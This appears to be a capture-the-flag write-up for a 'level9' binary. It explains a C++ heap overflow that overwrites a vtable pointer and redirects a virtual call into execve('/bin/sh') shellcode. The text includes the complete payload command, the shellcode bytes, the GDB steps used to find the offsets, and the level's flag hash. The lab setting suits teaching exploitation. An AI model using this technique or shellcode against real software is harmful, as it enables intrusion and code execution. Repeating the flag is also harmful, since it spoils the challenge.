# Intro

This section explains how each important value inside the payload was discovered using reverse engineering and GDB analysis.

Payload:

```bash
./level9 $(python -c 'print("\x0c\xa0\x04\x08" + "A"*104 + "\x0c\xa0\x04\x08" + "\x31\xc0\x50\x68\x2f\x2f\x73\x68\x68\x2f\x62\x69\x6e\x89\xe3\x89\xc1\x89\xc2\xb0\x0b\xcd\x80")')
```

# Step by step guide

## Step 1 — Find the Object Allocation Size

The first thing to identify is:

```text
How large is the vulnerable heap object?
```

Open the binary in GDB:

```bash
gdb ./level9
```

Disassemble `main`:

```gdb
disassemble main
```

You will find an allocation similar to:

```asm
movl   $0x6c, (%esp)
call   0x80484b0 <_Znwj@plt>
```

This means:

```text
operator new(0x6c)
```

The object size is therefore:

```text
0x6c = 108 bytes
```

---

## Step 2 — Deduce the Padding Size

C++ objects on 32-bit systems usually begin with:

```text
[vptr][object fields]
```

The virtual pointer (`vptr`) occupies:

```text
4 bytes
```

So:

```text
108 - 4 = 104
```

This reveals the padding length:

```python
"A"*104
```

Purpose:

```text
Fill Object A completely until reaching Object B's vptr.
```

---

## Step 3 — Locate the Heap Address

The payload uses:

```text
0x0804a00c
```

This value is discovered dynamically.

Set a breakpoint after heap allocation:

```gdb
break *main
run AAAA
```

Step through allocations:

```gdb
nexti
nexti
```

Inspect registers:

```gdb
info registers
```

Usually the heap pointer returned from `new` is stored in:

```text
EAX
```

Example:

```text
eax            0x804a008
```

Now inspect nearby heap memory:

```gdb
x/32wx 0x804a000
```

Example:

```text
0x804a008:  0x08048848
0x804a00c:  0x41414141
```

The shellcode begins at:

```text
0x0804a00c
```

This becomes the fake vtable address and execution target.

Little-endian encoding:

```text
0x0804a00c → \x0c\xa0\x04\x08
```

---

## Step 4 — Confirm Heap Layout

To verify the overflow reaches the next object:

Run with a cyclic pattern or repeated bytes:

```bash
run $(python -c 'print("A"*120)')
```

Then inspect heap memory:

```gdb
x/40wx 0x0804a000
```

You will eventually observe:

```text
0x41414141
```

inside the neighboring object.

This confirms:

```text
Object A overflow → Object B vptr overwrite
```

---

## Step 5 — Locate the Virtual Call

Disassemble the vulnerable method:

```gdb
disassemble main
```

Eventually you will find an indirect call similar to:

```asm
mov    (%eax), %edx
mov    (%edx), %edx
call   *%edx
```

This is the critical C++ virtual dispatch sequence.

Explanation:

| Instruction | Meaning |
|---|---|
| `mov (%eax), %edx` | Load object's vtable pointer |
| `mov (%edx), %edx` | Load first virtual function |
| `call *%edx` | Jump to function pointer |

If we overwrite the object's vptr:

```text
Object->vptr = 0x0804a00c
```

then execution follows our fake structure instead.

---

## Step 6 — Understand Why the Address Appears Twice

The payload contains:

```text
\x0c\xa0\x04\x08
```

two times.

### First occurrence

Placed at start of payload:

```text
Fake function pointer
```

The CPU eventually interprets this as:

```text
Function address to execute
```

---

### Second occurrence

Placed after 104 bytes:

```text
Overwrite Object B's vptr
```

This tricks the program into believing:

```text
The vtable is located at 0x0804a00c
```

---

## Step 7 — Verify the Corruption

After overflow execution:

Inspect the corrupted object:

```gdb
x/16wx 0x0804a070
```

You should see:

```text
0x0804a00c
```

inside the overwritten vptr field.

This confirms successful control-flow corruption.

---

## Step 8 — Understand the Shellcode

The final bytes:

```text
\x31\xc0\x50\x68\x2f\x2f\x73\x68...
```

are standard Linux x86 shellcode.

Disassemble it using:

```bash
echo -ne "\x31\xc0\x50\x68\x2f\x2f\x73\x68" > shellcode.bin
ndisasm -b32 shellcode.bin
```

Typical instructions:

| Opcode | Meaning |
|---|---|
| `xor eax,eax` | Clear register |
| `push //sh` | Push string |
| `push /bin` | Push string |
| `mov ebx,esp` | Point to string |
| `int 0x80` | System call |

Final effect:

```c
execve("/bin/sh")
```

---

# Full Exploit Logic

## Memory Layout Before Overflow

```text
[ Object A ][ Object B ]
```

---

## After Overflow

```text
[ Fake vtable + shellcode ][ Corrupted Object B ]
```

Where:

```text
ObjectB->vptr = 0x0804a00c
```

---

## Virtual Call Execution

Program executes:

```asm
call *%edx
```

But `%edx` now resolves into attacker-controlled heap memory.

Execution jumps directly into shellcode.

---

# Quick Reference Table

| Payload Field | Source | How It Was Found |
|---|---|---|
| `104` | Object size minus vptr | `new(0x6c)` analysis |
| `0x0804a00c` | Heap buffer address | GDB heap inspection |
| repeated address | Fake vtable + fake function pointer | Virtual dispatch analysis |
| shellcode | Linux x86 execve payload | Standard shellcode |

---

# Minimal GDB Workflow

```gdb
gdb ./level9
disassemble main
break *main
run AAAA
info registers
x/40wx 0x0804a000
```

Useful commands:

```gdb
info proc mappings
x/20wx ADDRESS
info registers
bt
```

# Pass

```text
f3f0004b6f364cb5a4147e9ef827fa922a4861408845c26b6971ad770d906728
```